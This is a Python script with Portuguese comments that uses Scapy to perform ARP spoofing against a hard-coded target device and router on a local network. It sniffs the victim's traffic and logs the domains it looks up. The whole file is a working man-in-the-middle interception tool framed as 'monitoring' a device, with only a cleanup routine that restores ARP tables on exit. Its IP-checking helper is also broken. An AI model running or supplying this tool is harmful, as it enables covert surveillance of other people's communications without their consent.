import os
import sys
import time
import threading
from scapy.all import ARP, send, sniff, IP, DNS

# CONFIGURAÇÕES DA REDE
TEST_IP_ALVO = "192.168.18.4"      # IP do dispositivo que quer monitorizar
TEST_IP_GATEWAY = "192.168.18.1"    # IP do seu roteador

def check_ip(ip):
    if ip.count(".") != 4:return 0
    groups = ip.split(".")
    for n in groups:
        if len(n) <= 3:return ip
        else: return None

def obter_mac(ip):
    """Descobre o endereço MAC de um IP enviando um pedido ARP legítimo."""
    from scapy.all import srp, Ether
    resposta, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=ip), timeout=2, verbose=False)
    for _, rcv in resposta:
        return rcv[Ether].src
    return None

def arp_spoof(target_ip, gateway_ip, target_mac, gateway_mac):
    """Mantém o ataque ARP ativo enviando pacotes falsificados continuamente."""
    packet_target = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=gateway_ip)
    packet_gateway = ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac, psrc=target_ip)
    
    print("[*] A iniciar o redirecionamento ARP... Pressione Ctrl+C para parar.")
    while True:
        try:
            send(packet_target, verbose=False)
            send(packet_gateway, verbose=False)
            time.sleep(2)
        except KeyboardInterrupt:
            break

def analisar_pacote(pkt):
    """Processa e exibe informações sobre os pacotes intersetados."""
    if pkt.haslayer(IP):
        ip_src = pkt[IP].src
        ip_dst = pkt[IP].dst
        
        # Exemplo: Isolar e mostrar requisições DNS (sites que o dispositivo tenta aceder)
        if pkt.haslayer(DNS) and pkt[DNS].qr == 0:
            print(f"[DNS] Dispositivo {ip_src} está a aceder a: {pkt[DNS].qd.qname.decode('utf-8')}")
        else:
            # Mostra um resumo genérico do tráfego IP (Ignorando pacotes do próprio PC)
            print(f"[Tráfego] {ip_src} -> {ip_dst} ({len(pkt)} bytes)")

def restaurar_rede(target_ip, gateway_ip, target_mac, gateway_mac):
    """Restaura as tabelas ARP originais ao encerrar o script."""
    print("\n[*] A restaurar as tabelas ARP originais da rede...")
    packet_target = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=gateway_ip, hwsrc=gateway_mac)
    packet_gateway = ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac, psrc=target_ip, hwsrc=target_mac)
    send(packet_target, count=5, verbose=False)
    send(packet_gateway, count=5, verbose=False)
    print("[*] Rede restaurada com sucesso.")

def main(IP_ALVO = TEST_IP_ALVO, IP_GATEWAY = TEST_IP_GATEWAY):
    # 1. Obter os MACs necessários
    mac_alvo = obter_mac(IP_ALVO)
    mac_gateway = obter_mac(IP_GATEWAY)
    
    if not mac_alvo or not mac_gateway:
        print("[-] Erro: Não foi possível mapear os endereços MAC. Verifique os IPs.")
        sys.exit(1)
        
    print(f"[+] Alvo MAC: {mac_alvo} | Gateway MAC: {mac_gateway}")

    # 2. Iniciar o Spoofing numa thread separada para não bloquear a captura
    thread_spoof = threading.Thread(target=arp_spoof, args=(IP_ALVO, IP_GATEWAY, mac_alvo, mac_gateway))
    thread_spoof.daemon = True
    thread_spoof.start()

    # 3. Capturar o tráfego do dispositivo alvo
    print("[*] A iniciar a captura de tráfego...")
    filtro_rede = f"host {IP_ALVO}"
    
    try:
        # Captura continuamente e envia cada pacote para a função analisar_pacote
        sniff(filter=filtro_rede, prn=analisar_pacote, store=0)
    except KeyboardInterrupt:
        restaurar_rede(IP_ALVO, IP_GATEWAY, mac_alvo, mac_gateway)
        print("[*] Script encerrado.")

